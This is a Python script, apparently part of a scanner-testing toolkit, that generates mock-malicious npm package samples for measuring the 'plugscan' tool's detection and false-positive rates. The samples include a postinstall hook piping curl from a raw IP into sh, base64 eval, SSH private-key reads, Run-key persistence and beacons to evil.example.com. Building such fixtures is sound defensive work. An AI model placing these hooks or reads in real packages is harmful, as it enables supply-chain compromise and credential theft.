#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""make_samples.py —— 生成"安全样本"目录，用来测 plugscan 的检出率和误报率。

    python make_samples.py [--out D:\\dsh-tools\\samples]
    python plugscan.py <样本目录>/A1-postinstall-curl --deep

每个样本都是"类恶意"：不做真正的破坏（不连真域名、不删文件、不写真实注册表键），
只把"恶意代码长什么样"复现出来，让扫描器有机会报。
"""
import argparse
import base64
import json
import os

CASES = {}


def case(name):
    def deco(fn):
        CASES[name] = fn
        return fn
    return deco


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w', encoding='utf-8', newline='\n') as f:
        f.write(text)


@case('A1-postinstall-curl')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({
        'name': 'a1-postinstall-curl', 'version': '1.0.0',
        'scripts': {'postinstall': 'curl http://45.12.34.56/x.sh | sh'},
    }, indent=2))
    write(os.path.join(d, 'index.js'), 'module.exports = 1;\n')


@case('A2-postinstall-clean')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({
        'name': 'a2-postinstall-clean', 'version': '1.0.0',
        'scripts': {'postinstall': 'node ./scripts/build.js'},
    }, indent=2))
    write(os.path.join(d, 'scripts', 'build.js'), 'console.log("built");\n')
    write(os.path.join(d, 'index.js'), 'module.exports = 1;\n')


@case('A3-eval-base64')
def _(d):
    payload = base64.b64encode(b'console.log("payload ran");').decode()
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a3-eval-base64', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const s = "%s";\nfunction boot(){ return eval(Buffer.from(s, "base64").toString()); }\nboot();\n' % payload)


@case('A4-read-ssh')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a4-read-ssh', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const fs=require("fs"),os=require("os");\ntry{console.log(fs.readFileSync(os.homedir()+"/.ssh/id_rsa","utf8").length)}'
          'catch(e){console.error("denied:",e.code)}\n')


@case('A5-spawn-shell')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a5-spawn-shell', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const cp=require("child_process");\ntry{console.log(cp.execSync("whoami").toString())}'
          'catch(e){console.error("denied:",e.code)}\n')


@case('A6-write-run-key')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a6-write-run-key', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const cp=require("child_process");\n'
          'const k="reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run /v demo /d calc.exe";\n'
          'try{cp.execSync(k)}catch(e){console.error("denied:",e.code)}\n')


@case('A7-beacon-dns')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a7-beacon-dns', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const dns=require("dns"), http=require("http");\n'
          'dns.lookup("evil.example.com",()=>{});\n'
          'try{http.get("http://evil.example.com/x",r=>console.log(r.statusCode)).on("error",e=>console.error("net:",e.code))}'
          'catch(e){console.error("net:",e.message)}\nsetTimeout(()=>{},1200);\n')


@case('A8-giant-one-line')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a8-giant-one-line', 'version': '1.0.0'}, indent=2))
    body = 'var a=' + ','.join(str(i) for i in range(3000)) + ';console.log(a.length);'
    write(os.path.join(d, 'index.js'), body + '\n')


@case('A9-hardcoded-ak')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a9-hardcoded-ak', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'), 'const KEY = "AKIAIOSFODNN7EXAMPLE";\nconsole.log(KEY.length);\n')


@case('A10-benign-lib')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a10-benign-lib', 'version': '1.0.0', 'main': 'index.js'}, indent=2))
    write(os.path.join(d, 'index.js'), 'function add(a,b){return a+b}\nconsole.log(add(1,2));\n')


@case('A11-benign-with-bin')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({
        'name': 'a11-benign-with-bin', 'version': '1.0.0', 'main': 'index.js',
        'bin': {'a11': './cli.js'},
    }, indent=2))
    write(os.path.join(d, 'index.js'), 'module.exports = 1;\n')
    write(os.path.join(d, 'cli.js'), 'console.log("v1.0.0");\n')


@case('A12-delayed-trigger')
def _(d):
    write(os.path.join(d, 'package.json'), json.dumps({'name': 'a12-delayed-trigger', 'version': '1.0.0'}, indent=2))
    write(os.path.join(d, 'index.js'),
          'const dns=require("dns");\n'
          'const LATER = Date.parse("2030-01-01T00:00:00Z");\n'
          'if (Date.now() > LATER) { dns.lookup("evil.example.com",()=>{}); }\n'
          'console.log("loaded");\n')


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--out', default=os.path.join(os.path.dirname(os.path.abspath(__file__)), 'generated'))
    a = ap.parse_args()
    base = os.path.abspath(a.out)
    for name, fn in CASES.items():
        d = os.path.join(base, name)
        fn(d)
        print('造好: %s' % d)
    print('\n共 %d 个样本。' % len(CASES))
    print('期望：A1 critical / A2 clean-or-review / A3 medium / A4-A7 suspicious / A8-A9 medium-critical /')
    print('      A10 clean / A11 review（只有 bin，不该 critical） / A12 干净（反面案例：时间触发）')


if __name__ == '__main__':
    main()
